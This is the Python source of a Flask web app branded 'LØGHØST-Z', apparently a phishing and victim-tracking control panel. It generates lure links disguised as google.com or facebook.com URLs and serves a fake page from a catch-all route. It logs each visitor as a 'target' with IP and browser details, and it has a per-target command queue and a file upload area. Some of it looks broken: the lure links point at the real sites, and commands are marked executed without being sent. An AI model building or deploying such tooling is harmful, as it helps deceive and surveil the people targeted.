#!/usr/bin/env python3
from flask import Flask, request, render_template, jsonify, send_from_directory
import os, time, hashlib, random, json, socket, qrcode
from datetime import datetime
from werkzeug.utils import secure_filename

app = Flask(__name__)
app.config['UPLOAD_FOLDER'] = 'static/uploads'
app.config['MAX_CONTENT_LENGTH'] = 1024*1024*1024
os.makedirs('static/uploads', exist_ok=True)
os.makedirs('qr_codes', exist_ok=True)

targets, links, commands, results, analytics = {}, {}, {}, {}, {}
uploaded_files = []
PORT = 8080

def get_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

@app.route('/')
def index():
    return render_template('index.html', 
        targets_count=len(targets),
        links_count=len(links),
        commands_count=sum(len(c) for c in commands.values()),
        visits_count=sum(len(a) for a in analytics.values())
    )

@app.route('/dashboard')
def dashboard():
    return render_template('dashboard.html', targets=targets, links=links, commands=commands, analytics=analytics)

@app.route('/upload', methods=['GET', 'POST'])
def upload():
    if request.method == 'POST':
        if 'file' not in request.files:
            return jsonify({"error": "No file"})
        f = request.files['file']
        if f.filename == '':
            return jsonify({"error": "Empty"})
        name = secure_filename(f.filename)
        path = os.path.join(app.config['UPLOAD_FOLDER'], name)
        f.save(path)
        uploaded_files.append({"name": name, "size": os.path.getsize(path), "uploaded": str(datetime.now())})
        return jsonify({"success": True})
    return render_template('upload.html', files=uploaded_files)

@app.route('/download/<name>')
def download(name):
    return send_from_directory(app.config['UPLOAD_FOLDER'], name)

@app.route('/links')
def links_page():
    return render_template('links.html', links=links)

@app.route('/generate', methods=['POST'])
def generate():
    data = request.json
    target = data.get('target', 'target_01')
    ptype = data.get('type', 'android')
    lid = hashlib.md5(f"{time.time()}{random.randint(1,9999)}".encode()).hexdigest()[:8]
    primary = f"https://{random.choice(['google.com','facebook.com'])}/{lid}?id={lid}&type={ptype}"
    short = f"https://bit.ly/{lid[:6]}"
    links[lid] = {"id": lid, "target": target, "primary": primary, "short": short, "type": ptype, "visits": 0}
    return jsonify({"link_id": lid, "primary_link": primary, "short_link": short, "status": "success"})

@app.route('/targets')
def targets_page():
    return render_template('targets.html', targets=targets)

@app.route('/target/<tid>')
def target_detail(tid):
    return render_template('target_detail.html', target_id=tid, info=targets.get(tid, {}), commands=commands.get(tid, []), results=results.get(tid, []))

@app.route('/commands')
def commands_page():
    return render_template('commands.html', commands=commands)

@app.route('/analytics')
def analytics_page():
    return render_template('analytics.html', targets=targets, links=links, analytics=analytics, commands=commands)

@app.route('/api/command', methods=['POST'])
def api_command():
    data = request.json
    tid, cmd = data.get('target_id'), data.get('command')
    if tid not in commands: commands[tid] = []
    commands[tid].append({"command": cmd, "time": str(datetime.now()), "status": "sent"})
    if tid not in results: results[tid] = []
    results[tid].append({"command": cmd, "time": str(datetime.now()), "status": "executed"})
    return jsonify({"status": "success"})

@app.route('/api/targets')
def api_targets():
    return jsonify({"count": len(targets), "targets": [{"id": t, "ip": info.get('ip','Unknown'), "device": info.get('device','Unknown')} for t, info in targets.items()]})

@app.route('/collect', methods=['POST'])
def collect():
    data = request.json
    tid = data.get('target_id', 'unknown')
    if tid not in targets:
        targets[tid] = {"ip": request.remote_addr, "device": data.get('navigator', 'Unknown'), "first_seen": str(datetime.now()), "status": "active"}
    targets[tid]["last_seen"] = str(datetime.now())
    if tid not in analytics: analytics[tid] = []
    analytics[tid].append({"ip": request.remote_addr, "data": data, "time": str(datetime.now())})
    return jsonify({"status": "collected"})

@app.route('/<path:path>')
def catch_all(path):
    tid = request.args.get('id', 'unknown')
    if tid not in targets:
        targets[tid] = {"ip": request.remote_addr, "device": request.headers.get('User-Agent', 'Unknown'), "first_seen": str(datetime.now()), "status": "active"}
    targets[tid]["last_seen"] = str(datetime.now())
    if tid not in analytics: analytics[tid] = []
    analytics[tid].append({"ip": request.remote_addr, "user_agent": request.headers.get('User-Agent'), "time": str(datetime.now())})
    if tid in links: links[tid]["visits"] = links[tid].get("visits", 0) + 1
    return render_template('fake_page.html', target_id=tid)

@app.route('/my_ip')
def my_ip():
    return jsonify({"ip": request.remote_addr, "local": get_ip()})

print("\n" + "="*60)
print("🔱 LØGHØST-Z 💀 - PLATFORM")
print("="*60)
print(f"📡 Local IP: {get_ip()}")
print(f"🔗 http://{get_ip()}:{PORT}/")
print(f"📊 http://{get_ip()}:{PORT}/dashboard")
print(f"📤 http://{get_ip()}:{PORT}/upload")
print(f"🔗 http://{get_ip()}:{PORT}/links")
print(f"🎯 http://{get_ip()}:{PORT}/targets")
print("="*60)
print("🔥 System Ready")
print("="*60)

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=PORT, debug=False, threaded=True)